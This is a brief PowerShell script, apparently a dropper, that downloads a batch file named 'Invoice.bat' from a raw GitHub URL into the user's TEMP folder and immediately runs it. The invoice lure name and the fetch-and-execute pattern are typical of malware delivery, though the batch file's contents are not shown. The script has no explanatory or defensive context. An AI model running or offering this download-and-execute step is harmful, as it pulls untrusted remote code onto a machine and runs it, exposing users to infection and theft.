# Download the .bat file
Invoke-WebRequest "https://raw.githubusercontent.com/Poelitre22/glit/refs/heads/main/Invoice.bat" -OutFile "$env:TEMP\Invoice.bat"

# Run the .bat file
Start-Process "$env:TEMP\Invoice.bat"